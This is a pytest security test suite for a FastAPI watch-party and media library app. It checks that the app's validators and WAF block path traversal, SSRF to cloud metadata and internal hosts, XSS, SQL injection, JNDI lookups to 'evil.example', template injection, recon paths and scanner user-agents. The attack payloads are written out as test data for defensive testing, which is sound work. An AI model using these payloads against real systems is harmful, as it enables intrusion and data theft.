"""Automated security test suite verifying protections against Path Traversal,
SSRF, XSS/HTML injection, Session Token exposure (scoped WS tickets),
Rate Limiting, and HTTP Security Headers.
"""

import os
import socket
import sys
import time
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest
from fastapi.testclient import TestClient

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import main
from auth import create_session, hash_password
from db import clean_snapshot, connect, now, parse_snapshot
import security
from security import (
    create_ws_ticket,
    extract_client_ip,
    is_safe_public_hostname,
    rate_limiter,
    resolve_safe_upload_path,
    sanitize_avatar_url,
    sanitize_display_name,
    sanitize_guest_color,
    validate_room_code,
    validate_safe_external_url,
    validate_slug,
    verify_hostname_not_private_ip,
    verify_ws_ticket,
    waf_engine,
)


client = TestClient(main.app)


def _ensure_test_user(name: str = "SecTester", role: str = "member") -> tuple[int, str]:
    with connect() as conn:
        row = conn.execute("SELECT id FROM accounts WHERE name = ?", (name,)).fetchone()
        if row:
            uid = row["id"]
            conn.execute("UPDATE accounts SET role = ? WHERE id = ?", (role, uid))
        else:
            cur = conn.execute(
                "INSERT INTO accounts (name, password_hash, role, color, created_at) VALUES (?, ?, ?, ?, ?)",
                (name, hash_password("SecPass123!"), role, "#10b981", now()),
            )
            uid = cur.lastrowid
    return uid, create_session(uid)


class TestPathTraversalAndUploads:
    """Verify path traversal and symlink attacks are blocked on uploads and static serving."""

    def test_resolve_safe_upload_path_blocks_traversal(self, tmp_path: Path):
        for payload in [
            "../secret.png",
            "../../etc/passwd",
            "..\\..\\windows\\win.ini",
            "1/../../secret.jpg",
            "1.jpg\x00.png",
            "shell.php",
            "script.svg",
            "exploit.html",
            ".hidden.png",
        ]:
            with pytest.raises(Exception):
                resolve_safe_upload_path(tmp_path, payload)

    def test_resolve_safe_upload_path_blocks_symlinks(self, tmp_path: Path):
        outside = tmp_path / "outside_secret.jpg"
        outside.write_bytes(b"secret")
        upload_dir = tmp_path / "uploads"
        upload_dir.mkdir()
        symlink_file = upload_dir / "999.jpg"
        symlink_file.symlink_to(outside)

        with pytest.raises(Exception) as exc_info:
            resolve_safe_upload_path(upload_dir, "999.jpg")
        assert getattr(exc_info.value, "status_code", 403) == 403

    def test_profile_pictures_endpoint_blocks_invalid_filenames(self):
        for bad_name in ["..%2Fmain.py", "main.py", "test.svg", "123.php", "..\\auth.py"]:
            res = client.get(f"/profile-pictures/{bad_name}")
            assert res.status_code in (400, 404)


class TestSSRFProtection:
    """Verify SSRF protections block loopback, RFC1918 private IPs, link-local metadata, and internal hosts."""

    @pytest.mark.parametrize(
        "unsafe_host",
        [
            "localhost",
            "127.0.0.1",
            "127.0.0.53",
            "0.0.0.0",
            "169.254.169.254",
            "10.0.0.1",
            "172.16.0.1",
            "192.168.1.1",
            "[::1]",
            "::1",
            "metadata.google.internal",
            "redis.local",
            "db.internal",
            "vixsrc.to:8080",
            "user:pass@vixsrc.to",
            "2130706433",  # decimal IP for 127.0.0.1
        ],
    )
    def test_is_safe_public_hostname_rejects_internal_targets(self, unsafe_host: str):
        assert is_safe_public_hostname(unsafe_host) is False

    def test_is_safe_public_hostname_accepts_valid_domains(self):
        assert is_safe_public_hostname("vixsrc.to") is True
        assert is_safe_public_hostname("vixcloud.co") is True
        assert is_safe_public_hostname("image.tmdb.org") is True

    def test_validate_safe_external_url_blocks_ssrf_and_bad_schemes(self):
        for bad_url in [
            "http://127.0.0.1:8000/health",
            "http://169.254.169.254/latest/meta-data/",
            "https://localhost/admin",
            "javascript:alert(1)",
            "file:///etc/passwd",
            "data:text/html,<script>alert(1)</script>",
            "https://user:pass@example.com/pic.png",
        ]:
            with pytest.raises(ValueError):
                validate_safe_external_url(bad_url)

    def test_admin_settings_domains_rejects_ssrf_targets(self):
        _, admin_token = _ensure_test_user("SecAdmin", role="admin")
        for bad_domain in ["127.0.0.1", "169.254.169.254", "localhost", "192.168.1.1", "internal.local"]:
            res = client.put(
                "/settings/domains",
                json={"vixsrcDomain": bad_domain},
                headers={"Authorization": f"Bearer {admin_token}"},
            )
            assert res.status_code == 422

    def test_admin_settings_optional_provider_domains_reject_ssrf(self):
        _, admin_token = _ensure_test_user("SecAdmin", role="admin")
        for bad_domain in ["127.0.0.1", "localhost", "10.0.0.5", "evil.internal"]:
            res = client.put(
                "/settings/domains",
                json={"vixsrcDomain": "vixsrc.to", "bingeapiDomain": bad_domain},
                headers={"Authorization": f"Bearer {admin_token}"},
            )
            assert res.status_code == 422


class TestXSSAndInputSanitization:
    """Verify XSS and injection payloads are rejected or stripped across accounts, library, and Watch Party."""

    def test_display_name_rejects_html_tags_and_control_chars(self):
        stripped = sanitize_display_name("<script>alert(1)</script>")
        assert "<" not in stripped and ">" not in stripped
        assert sanitize_display_name("User\x00Name") == "UserName"
        with pytest.raises(ValueError):
            sanitize_display_name("<><>\x00\x07")
        assert sanitize_display_name("  Mario Rossi  ") == "Mario Rossi"

    def test_snapshot_sanitizes_html_and_javascript_urls(self):
        raw = {
            "slug": "550-movie-fight-club",
            "name": "<img src=x onerror=alert(1)>Fight Club",
            "posterUrl": "javascript:alert(document.cookie)",
            "backdropUrl": "https://image.tmdb.org/t/p/original/abc.jpg",
            "genres": ["<b>Azione</b>", "Dramma"],
        }
        cleaned_json = clean_snapshot(raw)
        parsed = parse_snapshot(cleaned_json)
        assert "<" not in parsed["name"]
        assert ">" not in parsed["name"]
        assert parsed["posterUrl"] == ""
        assert parsed["backdropUrl"] == "https://image.tmdb.org/t/p/original/abc.jpg"
        assert "<" not in parsed["genres"][0]

    def test_slug_validation_blocks_traversal_and_xss(self):
        for bad_slug in ["../etc/passwd", "550-movie<script>", "slug/with/slash", "slug with spaces"]:
            with pytest.raises(Exception):
                validate_slug(bad_slug)
        assert validate_slug("550-movie-fight-club") == "550-movie-fight-club"

    def test_watch_party_guest_inputs_sanitized(self):
        res = client.post(
            "/party/create",
            json={
                "media": {
                    "slug": "550-movie-fight-club",
                    "tmdbId": 550,
                    "type": "movie",
                    "titleName": "<script>Evil</script>Fight Club",
                },
                "guestId": "guest-xss",
                "guestName": "<svg onload=alert(1)>Hacker",
                "guestColor": "red; background:url(javascript:alert(1))",
                "guestAvatar": "javascript:alert(1)",
            },
        )
        assert res.status_code == 200
        data = res.json()
        member = data["members"][0]
        assert "<" not in member["name"]
        assert member["color"] == "#f59e0b"
        assert member["profilePicture"] is None
        assert "<" not in data["media"]["titleName"]


class TestScopedWebSocketTickets:
    """Verify short-lived HMAC WebSocket tickets work and prevent raw session token exposure."""

    def test_ws_ticket_lifecycle_and_tamper_resistance(self):
        uid, session_token = _ensure_test_user("TicketUser")
        res = client.get("/party/ws-ticket", headers={"Authorization": f"Bearer {session_token}"})
        assert res.status_code == 200
        ticket = res.json()["ticket"]
        assert ticket is not None
        assert ticket.startswith(f"ws.{uid}.")
        assert ticket != session_token

        # Verify valid ticket resolves to user ID
        assert verify_ws_ticket(ticket) == uid

        # Tampered signature or account ID must fail verification
        parts = ticket.split(".")
        tampered_uid = ".".join(["ws", "99999", parts[2], parts[3], parts[4]])
        assert verify_ws_ticket(tampered_uid) is None

        tampered_sig = ".".join(parts[:-1] + ["0" * 64])
        assert verify_ws_ticket(tampered_sig) is None

        # Expired ticket must fail verification
        expired_ticket = create_ws_ticket(uid, now_ms=1000)
        assert verify_ws_ticket(expired_ticket) is None

    def test_websocket_accepts_scoped_ws_ticket(self):
        uid, session_token = _ensure_test_user("WsTicketHost")
        ticket = create_ws_ticket(uid)

        create_res = client.post(
            "/party/create",
            json={"media": {"slug": "550-movie", "tmdbId": 550, "type": "movie"}},
            headers={"Authorization": f"Bearer {session_token}"},
        )
        code = create_res.json()["code"]

        with client.websocket_connect(f"/ws/party/{code}?token={ticket}") as ws:
            msg = ws.receive_json()
            assert msg["type"] == "ROOM_STATE"
            assert msg["yourAccountId"] == uid


class TestRateLimitingAndSecurityHeaders:
    """Verify rate limiting and HTTP security response headers."""

    def test_security_headers_present_and_docs_disabled(self):
        res = client.get("/health")
        assert res.status_code == 200
        assert res.headers.get("X-Content-Type-Options") == "nosniff"
        assert res.headers.get("X-Frame-Options") == "SAMEORIGIN"
        assert res.headers.get("Referrer-Policy") == "strict-origin-when-cross-origin"
        assert "geolocation=()" in (res.headers.get("Permissions-Policy") or "")

        # Auth endpoints must include Cache-Control: no-store
        prof_res = client.get("/auth/profiles")
        assert "no-store" in (prof_res.headers.get("Cache-Control") or "")

        # OpenAPI docs disabled by default
        docs_res = client.get("/docs")
        assert docs_res.status_code == 404

    def test_sliding_window_rate_limiter_enforces_429(self):
        rate_limiter.clear()
        rate_limiter.enabled_in_tests = True
        try:
            for _ in range(5):
                res = client.post("/auth/register", json={"name": "ab", "password": "short"})
                assert res.status_code == 422  # reaches validation before rate limit cap
            # 6th attempt within window must be blocked with 429 Too Many Requests
            res_limited = client.post("/auth/register", json={"name": "ValidUser", "password": "ValidPassword123"})
            assert res_limited.status_code == 429
            assert "Retry-After" in res_limited.headers
        finally:
            rate_limiter.enabled_in_tests = False
            rate_limiter.clear()


class TestWAFAndAdvancedSecurity:
    """Verify two-layer WAF rules, auto-ban, DNS SSRF checks, redirect hop checks, and CSWSH origin checks."""

    def setup_method(self):
        waf_engine.clear()
        waf_engine.enabled_in_tests = True

    def teardown_method(self):
        waf_engine.enabled_in_tests = False
        waf_engine.clear()

    def test_waf_blocks_sqli_in_query_and_body(self):
        res_q = client.get("/search", params={"q": "1' UNION SELECT 1,2,3--"})
        assert res_q.status_code == 403
        assert res_q.headers.get("X-WAF-Block") == "sqli"

        res_b = client.post("/auth/register", json={"name": "admin' OR 1=1--", "password": "Password123"})
        assert res_b.status_code == 403
        assert res_b.headers.get("X-WAF-Block") == "sqli"

    def test_waf_blocks_xss_in_query_and_body(self):
        res_q = client.get("/search", params={"q": "<script>alert(1)</script>"})
        assert res_q.status_code == 403
        assert res_q.headers.get("X-WAF-Block") == "xss"

        res_b = client.post(
            "/party/create",
            json={
                "media": {"slug": "550-movie", "tmdbId": 550, "type": "movie"},
                "guestName": "<img src=x onerror=alert(1)>",
            },
        )
        assert res_b.status_code == 403
        assert res_b.headers.get("X-WAF-Block") == "xss"

    def test_waf_blocks_double_encoded_traversal_and_lfi(self):
        res = client.get("/search?q=%252e%252e%252fetc%252fpasswd")
        assert res.status_code == 403
        assert res.headers.get("X-WAF-Block") == "path-traversal"

    def test_waf_blocks_cmdi_ssti_and_jndi(self):
        res_jndi = client.get("/search", params={"q": "${jndi:ldap://evil.example/a}"})
        assert res_jndi.status_code == 403
        assert res_jndi.headers.get("X-WAF-Block") == "cmdi-ssti"

        res_ssti = client.get("/search", params={"q": "{{7*7}}"})
        assert res_ssti.status_code == 403
        assert res_ssti.headers.get("X-WAF-Block") == "cmdi-ssti"

    def test_waf_blocks_recon_paths_and_scanners(self):
        for recon_path in ["/.env", "/.git/config", "/wp-login.php", "/phpmyadmin"]:
            res = client.get(recon_path)
            assert res.status_code == 403
            assert res.headers.get("X-WAF-Block") == "recon-path"

        waf_engine.clear()
        for ua in ["sqlmap/1.7", "Mozilla/5.0 Nikto/2.1.6"]:
            res_ua = client.get("/health", headers={"User-Agent": ua})
            assert res_ua.status_code == 403
            assert res_ua.headers.get("X-WAF-Block") == "bad-user-agent"

    def test_waf_rejects_disallowed_method_and_oversized_payload(self):
        res_method = client.request("TRACE", "/health")
        assert res_method.status_code == 405
        assert res_method.headers.get("X-WAF-Block") == "invalid-method"

        oversized = "a" * (300 * 1024)
        res_big = client.post("/auth/register", json={"name": oversized, "password": "Password123"})
        assert res_big.status_code == 413
        assert res_big.headers.get("X-WAF-Block") == "payload-too-large"

    def test_waf_auto_bans_repeat_offenders(self):
        for _ in range(5):
            res = client.get("/.env")
            assert res.status_code == 403
        # Subsequent clean request must be blocked with ip-banned + Retry-After
        res_clean = client.get("/health")
        assert res_clean.status_code == 403
        assert res_clean.headers.get("X-WAF-Block") == "ip-banned"
        assert "Retry-After" in res_clean.headers

    def test_waf_allows_legitimate_titles_without_false_positives(self):
        assert client.get("/health").status_code == 200
        for legitimate_title in [
            "L'amore ai tempi del colera",
            "O'Brien",
            "Mission: Impossible",
            "Mr. & Mrs. Smith",
            "100% Wolf",
        ]:
            res = client.post(
                "/party/create",
                json={
                    "media": {
                        "slug": "550-movie-test",
                        "tmdbId": 550,
                        "type": "movie",
                        "titleName": legitimate_title,
                    },
                    "guestName": "Mario O'Connor",
                },
            )
            assert res.status_code == 200, f"False positive on {legitimate_title!r}"

    def test_dns_ssrf_check_blocks_private_and_metadata_ips(self):
        with patch("security.socket.getaddrinfo", return_value=[(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 0))]):
            assert verify_hostname_not_private_ip("127.0.0.1.nip.io") is False
        with patch("security.socket.getaddrinfo", return_value=[(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("169.254.169.254", 0))]):
            assert verify_hostname_not_private_ip("metadata-alias.example.com") is False
        with patch("security.socket.getaddrinfo", return_value=[(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0))]):
            assert verify_hostname_not_private_ip("example.com") is True

    def test_vixsrc_redirect_blocks_hop_by_hop_ssrf(self):
        orig = main.VIXSRC_DOMAIN
        try:
            main.VIXSRC_DOMAIN = "vixsrc.to"
            hop1 = MagicMock()
            hop1.status_code = 302
            hop1.headers = {"location": "http://169.254.169.254/latest/meta-data/"}
            hop1.url = "https://vixsrc.to"
            with patch("main.requests.get", return_value=hop1) as mock_get:
                res = main.check_vixsrc_redirect(force=True)
            assert mock_get.call_count == 1
            assert res["redirected"] is False
            assert "untrusted or blocked" in (res.get("error") or "")
        finally:
            main.VIXSRC_DOMAIN = orig

    def test_websocket_blocks_disallowed_origin_when_cors_restricted(self):
        uid, session_token = _ensure_test_user("WsOriginHost")
        create_res = client.post(
            "/party/create",
            json={"media": {"slug": "550-movie", "tmdbId": 550, "type": "movie"}},
            headers={"Authorization": f"Bearer {session_token}"},
        )
        code = create_res.json()["code"]
        ticket = create_ws_ticket(uid)

        with patch.dict("os.environ", {"SC_CORS_ORIGINS": "https://app.example.com"}):
            with pytest.raises(Exception):
                with client.websocket_connect(
                    f"/ws/party/{code}?token={ticket}",
                    headers={"Origin": "https://evil.attacker.example"},
                ):
                    pass

    def test_extract_client_ip_blocks_spoofing_and_picks_rightmost_global(self):
        # Untrusted direct remote client must ignore all forwarded headers
        with patch.dict("os.environ", {"SC_TRUST_PROXY": "0"}):
            assert (
                extract_client_ip(
                    "198.51.100.42",
                    {
                        "x-forwarded-for": "1.1.1.1, 203.0.113.9",
                        "x-real-ip": "8.8.8.8",
                        "cf-connecting-ip": "9.9.9.9",
                    },
                )
                == "198.51.100.42"
            )
            # IPv4-mapped IPv6 gets normalized
            assert extract_client_ip("::ffff:198.51.100.7", {}) == "198.51.100.7"

        # Trusted proxy picks rightmost global IP from XFF (ignores attacker-spoofed 1.1.1.1)
        # Note: 93.184.216.34 is used because Python's ipaddress marks RFC 5737 TEST-NET ranges as private.
        with patch.dict("os.environ", {"SC_TRUST_PROXY": "1"}):
            assert (
                extract_client_ip(
                    "10.0.0.2",
                    {"x-forwarded-for": "1.1.1.1, 93.184.216.34, 10.0.0.1"},
                )
                == "93.184.216.34"
            )
            # Malformed IP headers are rejected safely
            assert (
                extract_client_ip(
                    "10.0.0.2",
                    {"x-real-ip": "not-an-ip;drop", "cf-connecting-ip": "999.999.999.999"},
                )
                == "10.0.0.2"
            )

    def test_waf_blocks_extended_xss_events_without_false_positives(self):
        for payload in ("<details ontoggle=alert(1)>", "<div onpointerenter=alert(1)>"):
            res = client.get("/search", params={"q": payload})
            assert res.status_code == 403
            assert res.headers.get("X-WAF-Block") == "xss"

        assert client.get("/search", params={"q": "Once Upon a Time"}).status_code != 403
        assert client.get("/health", params={"one": "1"}).status_code == 200

    def test_new_private_endpoints_include_no_store_cache_header(self):
        _, session_token = _ensure_test_user("CacheHeaderUser")
        headers = {"Authorization": f"Bearer {session_token}"}
        for path in ("/watched", "/lists", "/profile/stats", "/upcoming"):
            res = client.get(path, headers=headers)
            assert res.status_code == 200, f"Unexpected status on {path}: {res.status_code}"
            cc = (res.headers.get("Cache-Control") or "").lower()
            assert "no-store" in cc, f"Missing no-store on {path}: {cc!r}"

    def test_waf_and_rate_limiter_enforce_memory_bounds(self):
        with patch.object(security, "MAX_TRACKED_KEYS", 10):
            waf_engine.clear()
            for i in range(25):
                waf_engine.record_strike(f"203.0.113.{i}", "recon-path", "/.env")
            assert len(waf_engine._strikes) <= 10

            rate_limiter.clear()
            rate_limiter.enabled_in_tests = True
            try:
                for i in range(25):
                    fake_req = MagicMock()
                    fake_req.client.host = f"203.0.113.{i}"
                    fake_req.headers = {}
                    rate_limiter.check(fake_req, "memtest", 100, 60.0)
                assert len(rate_limiter._hits) <= 10
            finally:
                rate_limiter.enabled_in_tests = False
                rate_limiter.clear()

    def test_library_write_rate_limit_enforces_429(self):
        _, session_token = _ensure_test_user("WriteLimitUser")
        headers = {"Authorization": f"Bearer {session_token}"}
        rate_limiter.clear()
        rate_limiter.enabled_in_tests = True
        try:
            statuses = []
            for _ in range(95):
                # Invalid body still consumes write rate-limit bucket (FastAPI runs deps before? Actually check status)
                res = client.delete("/library/nonexistent-slug", headers=headers)
                statuses.append(res.status_code)
            assert 429 in statuses
        finally:
            rate_limiter.enabled_in_tests = False
            rate_limiter.clear()
